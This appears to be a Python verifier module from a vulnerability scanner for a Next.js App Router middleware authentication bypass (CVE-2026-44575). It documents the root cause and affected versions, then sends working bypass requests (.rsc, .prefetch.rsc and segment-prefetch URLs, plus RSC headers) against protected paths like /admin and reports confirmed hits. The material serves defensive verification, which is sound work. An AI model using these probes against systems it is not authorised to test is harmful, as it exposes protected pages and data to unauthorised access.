"""GHSA-267c-6grr-h53f / CVE-2026-44575 — Next.js App Router middleware
bypass via segment-prefetch (RSC transport) routes.

Affected: next >=15.2.0 <15.5.16, >=16.0.0 <16.2.5.
Patched:  15.5.16, 16.2.5.

ROOT CAUSE (confirmed via fix commit 25926510f8):

    `getMiddlewareMatchers` in `build/analysis/get-page-static-info.ts`
    generates the regex middleware uses to decide which requests to
    intercept. Pre-patch, the suffix portion of the matcher only
    covered Pages Router data routes (`.json` + `_next/data/<id>/`):

        source = `/:nextData(_next/data/[^/]{1,})?${source}${
          isRoot
            ? `(${nextConfig.i18n ? '|\\.json|' : ''}/?index|/?index\\.json)?`
            : '{(\\.json)}?'
        }`

    It did NOT cover the App Router transport suffixes:

        const RSC_SUFFIX                 = '.rsc'
        const RSC_PREFETCH_SUFFIX        = '.prefetch.rsc'
        const RSC_SEGMENTS_DIR_SUFFIX    = '.segments'
        const RSC_SEGMENT_SUFFIX         = '.segment.rsc'

    Post-patch, the matcher source is extended with
    `|.rsc|.segments/.+\\.segment\\.rsc`, so requests like
    `/admin.rsc`, `/admin.prefetch.rsc`, and `/admin.segments/<x>.segment.rsc`
    now match the middleware rule too. Pre-patch, those requests
    resolved to the same page handler as `/admin` (in minimal-mode
    deployments where `filesystem.ts` normalizes RSC URLs) but bypassed
    the middleware check.

PROBE FORM:

    GET /<protected_path>.rsc
    GET /<protected_path>.prefetch.rsc
    GET /<protected_path>.segments/__PAGE__.segment.rsc

    When the bypass fires, the response is 200 with an RSC Flight
    payload (lines starting `0:`, `1:I[…]`) — that's the protected
    page content rendered for an RSC navigation.

DEPLOYMENT REQUIREMENT:

    The RSC URL resolution to the same page happens in `filesystem.ts`
    under `if (opts.minimalMode)`. Minimal mode is enabled in:
        - Vercel-hosted Next.js deployments
        - Self-hosted deployments running `node .next/standalone/server.js`
          with `NEXT_PRIVATE_MINIMAL_MODE=1` AND infra that sets
          `x-matched-path` headers correctly
        - Adapter-style deployments (Open Next, SST, etc.)

    Plain `next start` and basic `output: standalone` without the
    infra glue won't normalize `.rsc` URLs and return 404 instead.
    The bypass therefore primarily affects production
    Vercel/serverless deployments.
"""
from __future__ import annotations

import asyncio
from typing import Optional

from .base import (
    Result,
    VersionBasedVerifier,
    build_http_request,
    parse_headers,
    parse_status_line,
    raw_send,
    response_body,
)


DEFAULT_PROTECTED_PATHS = [
    "/admin", "/admin/",
    "/dashboard", "/dashboard/",
    "/account", "/settings",
    "/api/admin",
]


# A minimal Next-Router-State-Tree.
NEXT_ROUTER_STATE_TREE = (
    "%5B%22%22%2C%7B%22children%22%3A%5B%22__PAGE__%22%2C%7B%7D%5D%7D%5D"
)


def _baseline_is_blocked(resp: str) -> bool:
    status, _ = parse_status_line(resp)
    if status in (401, 403):
        return True
    if status in (301, 302, 303, 307, 308):
        loc = parse_headers(resp).get("location", "").lower()
        return any(k in loc for k in ("login", "signin", "auth", "sso"))
    return False


def _bypass_looks_real(probe_resp: str, baseline_resp: str) -> tuple[bool, str]:
    status, _ = parse_status_line(probe_resp)
    if status not in (200, 206):
        return False, f"variant status {status}"
    body = response_body(probe_resp)
    base_body = response_body(baseline_resp)
    if len(body) < 20:
        return False, f"body too short ({len(body)})"
    if abs(len(body) - len(base_body)) < 32:
        return False, "body size matches baseline"
    headers = parse_headers(probe_resp)
    ct = headers.get("content-type", "")
    if "text/x-component" in ct:
        return True, "Content-Type: text/x-component (RSC payload)"
    if any(body.lstrip().startswith(p) for p in ("0:", "1:", "2:")):
        return True, "RSC Flight payload format"
    return True, f"200 OK with {len(body)} bytes, baseline differed"


class Verifier(VersionBasedVerifier):
    GHSA_ID = "GHSA-267c-6grr-h53f"
    CVE = "CVE-2026-44575"
    TITLE = "App Router middleware bypass via segment-prefetch / RSC"
    KIND = "auth_bypass"
    AFFECTED = ">=15.2.0 <15.5.16, >=16.0.0 <16.2.5"
    PATCHED = "15.5.16, 16.2.5"

    def __init__(self, *args, probe_path: Optional[str] = None, **kwargs):
        super().__init__(*args, **kwargs)
        self.probe_path_override = probe_path

    def active_probe(self, target, host, port, is_tls, host_header):
        paths = ([self.probe_path_override]
                 if self.probe_path_override
                 else list(DEFAULT_PROTECTED_PATHS))

        async def _send(path: str, headers: dict):
            payload = build_http_request("GET", path, host_header,
                                         headers=headers)
            resp, _ = await raw_send(host, port, is_tls, payload,
                                     self.timeout, self.insecure)
            return resp

        async def _run():
            for path in paths:
                baseline = await _send(path, {})
                if not _baseline_is_blocked(baseline):
                    continue
                # Strip trailing slash for suffix-style variants
                p = path.rstrip("/")
                variants = [
                    # Canonical transport URLs from the fix commit
                    (".rsc suffix",                 f"{p}.rsc", {}),
                    (".prefetch.rsc suffix",        f"{p}.prefetch.rsc", {}),
                    (".segments + .segment.rsc",
                     f"{p}.segments/__PAGE__.segment.rsc", {}),
                    # Header-only variants (Vercel-style infra may set
                    # x-matched-path to resolve these to the page)
                    ("RSC header on canonical",     path,
                     {"RSC": "1",
                      "Next-Router-State-Tree": NEXT_ROUTER_STATE_TREE}),
                    ("RSC prefetch header",         path,
                     {"RSC": "1", "Next-Router-Prefetch": "1",
                      "Next-Router-State-Tree": NEXT_ROUTER_STATE_TREE}),
                ]
                for label, var_path, var_headers in variants:
                    if label is None:
                        continue
                    resp = await _send(var_path, var_headers)
                    ok, why = _bypass_looks_real(resp, baseline)
                    if ok:
                        return {
                            "path": path,
                            "variant": label,
                            "var_path": var_path,
                            "baseline_status": parse_status_line(baseline)[0],
                            "bypass_status": parse_status_line(resp)[0],
                            "why": why,
                        }
            return None

        try:
            hit = asyncio.run(_run())
        except Exception:
            return None
        if hit:
            return Result.vulnerable(
                self.GHSA_ID, self.CVE, target,
                evidence=(f"{hit['variant']} on {hit['path']}: "
                          f"{hit['baseline_status']}→{hit['bypass_status']} "
                          f"— {hit['why']}"),
                impact_confirmed=True,
                confidence="certain",
                extras=hit,
            )
        return None
